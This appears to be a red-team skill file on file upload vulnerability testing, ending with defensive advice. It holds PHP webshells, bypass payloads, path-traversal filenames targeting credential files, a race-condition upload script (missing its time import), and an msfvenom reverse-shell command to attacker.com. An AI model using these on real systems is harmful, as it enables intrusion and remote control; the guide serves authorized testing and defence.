---
name: file-upload-testing
description: "Professional techniques and methodology for file upload vulnerability testing."
metadata:
  version: "1.0.0"
  tags: [penetration-testing, red-team]
---

# File Upload Vulnerability Testing

## Overview

File upload functionality is common in web applications, but it carries various security risks. This skill provides methods for detecting, exploiting, and preventing file upload vulnerabilities.

## Vulnerability Types

### 1. Unvalidated File Type

**Client-side validation only:**
```javascript
// Can be bypassed
if (!file.name.endsWith('.jpg')) {
  alert('Only images are allowed');
}
```

### 2. Unvalidated File Content

**Only checks the extension:**
```php
// Dangerous code
if (pathinfo($_FILES['file']['name'], PATHINFO_EXTENSION) == 'jpg') {
  move_uploaded_file($_FILES['file']['tmp_name'], 'uploads/' . $filename);
}
```

### 3. Path Traversal

**Unfiltered filename:**
```
filename: ../../../etc/passwd
filename: ..\..\..\windows\system32\config\sam
```

### 4. Filename Overwrite

**Predictable filenames:**
```
uploads/1.jpg
uploads/2.jpg
```

## Testing Methods

### 1. Basic Detection

**Test various file types:**
- .php, .jsp, .asp, .aspx
- .php3, .php4, .php5, .phtml
- .jspx, .jspf
- .htaccess, .htpasswd

**Test double extensions:**
```
shell.php.jpg
shell.jpg.php
```

**Test case variations:**
```
shell.PHP
shell.PhP
```

### 2. Content-Type Bypass

**Modify Content-Type:**
```
Content-Type: image/jpeg
# But the file content is PHP code
```

**Magic Bytes:**
```php
// Prepend an image header before the PHP code
GIF89a<?php phpinfo(); ?>
```

### 3. Parsing Vulnerabilities

**Apache parsing vulnerability:**
```
shell.php.xxx  # Apache may parse this as PHP
```

**IIS parsing vulnerability:**
```
shell.asp;.jpg
shell.asp:.jpg
```

**Nginx parsing vulnerability:**
```
shell.jpg%00.php
```

### 4. Race Conditions

**Access the file immediately after upload:**
```python
# Upload a .php file and access it after upload completes but before it is deleted
import requests
import threading

def upload():
    files = {'file': ('shell.php', '<?php system($_GET["cmd"]); ?>')}
    requests.post('http://target.com/upload', files=files)

def access():
    time.sleep(0.1)
    requests.get('http://target.com/uploads/shell.php?cmd=id')

threading.Thread(target=upload).start()
threading.Thread(target=access).start()
```

## Exploitation Techniques

### PHP WebShell

**Basic WebShell:**
```php
<?php system($_GET['cmd']); ?>
```

**Webshell one-liner:**
```php
<?php eval($_POST['a']); ?>
```

**Bypass filtering:**
```php
<?php
$_GET['cmd']($_POST['a']);
// Usage: ?cmd=system
```

### .htaccess Exploitation

**Upload .htaccess:**
```
AddType application/x-httpd-php .jpg
```

**Then upload shell.jpg (which actually contains PHP code)**

### Image Webshells

**GIF image webshell:**
```php
GIF89a
<?php
phpinfo();
?>
```

**PNG image webshell:**
```bash
# Use a tool to embed PHP code into a PNG
python3 png2php.py shell.php shell.png
```

### Combining with File Inclusion

**If a file inclusion vulnerability exists:**
```
# Upload an image containing PHP code
# Then execute it via file inclusion
?file=uploads/shell.jpg
```

## Bypass Techniques

### Extension Bypass

**Double extensions:**
```
shell.php.jpg
shell.php;.jpg
shell.php%00.jpg
```

**Case variations:**
```
shell.PHP
shell.PhP
```

**Special characters:**
```
shell.php.
shell.php 
shell.php%20
```

### Content-Type Bypass

**Modify request headers:**
```
Content-Type: image/jpeg
Content-Type: image/png
Content-Type: image/gif
```

### Magic Bytes Bypass

**Add file header:**
```php
// JPEG
\xFF\xD8\xFF\xE0<?php phpinfo(); ?>

// GIF
GIF89a<?php phpinfo(); ?>

// PNG
\x89\x50\x4E\x47<?php phpinfo(); ?>
```

### Code Obfuscation

**Use short tags:**
```php
<?= system($_GET['cmd']); ?>
```

**Use variables:**
```php
<?php
$a='sys';
$b='tem';
$a.$b($_GET['cmd']);
```

## Tool Usage

### Burp Suite

1. Intercept the file upload request
2. Modify the filename and content
3. Test various bypass techniques

### Upload Bypass

```bash
# Test file uploads using various techniques
python upload_bypass.py -u http://target.com/upload -f shell.php
```

### WebShell Generation

```bash
# Generate various WebShells
msfvenom -p php/meterpreter/reverse_tcp LHOST=attacker.com LPORT=4444 -f raw > shell.php
```

## Verification and Reporting

### Verification Steps

1. Confirm that a malicious file can be uploaded
2. Verify that the file can be executed
3. Assess the impact (command execution, data exfiltration, etc.)
4. Record the complete PoC

### Key Reporting Points

- Vulnerability location and upload functionality
- Uploadable file types and execution method
- Complete exploitation steps and PoC
- Remediation recommendations (file type validation, content inspection, secure storage, etc.)

## Protective Measures

### Recommended Approach

1. **File type whitelist**
   ```python
   ALLOWED_EXTENSIONS = {'jpg', 'png', 'gif'}
   ext = filename.rsplit('.', 1)[1].lower()
   if ext not in ALLOWED_EXTENSIONS:
       raise ValueError("File type not allowed")
   ```

2. **File content validation**
   ```python
   import magic
   file_type = magic.from_buffer(file_content, mime=True)
   if not file_type.startswith('image/'):
       raise ValueError("Invalid file content")
   ```

3. **Rename files**
   ```python
   import uuid
   filename = str(uuid.uuid4()) + '.' + ext
   ```

4. **Isolated storage**
   - Store files outside the web root
   - Access files through a script proxy
   - Disable execute permissions

5. **File scanning**
   - Scan with antivirus software
   - Inspect file contents
   - Remove executable permissions

6. **Size limits**
   ```python
   MAX_SIZE = 5 * 1024 * 1024  # 5MB
   if file.size > MAX_SIZE:
       raise ValueError("File too large")
   ```

## Notes

- Perform testing only in authorized test environments
- Avoid uploading malicious files to production environments
- Clean up promptly after testing
- Be aware of parsing differences across servers
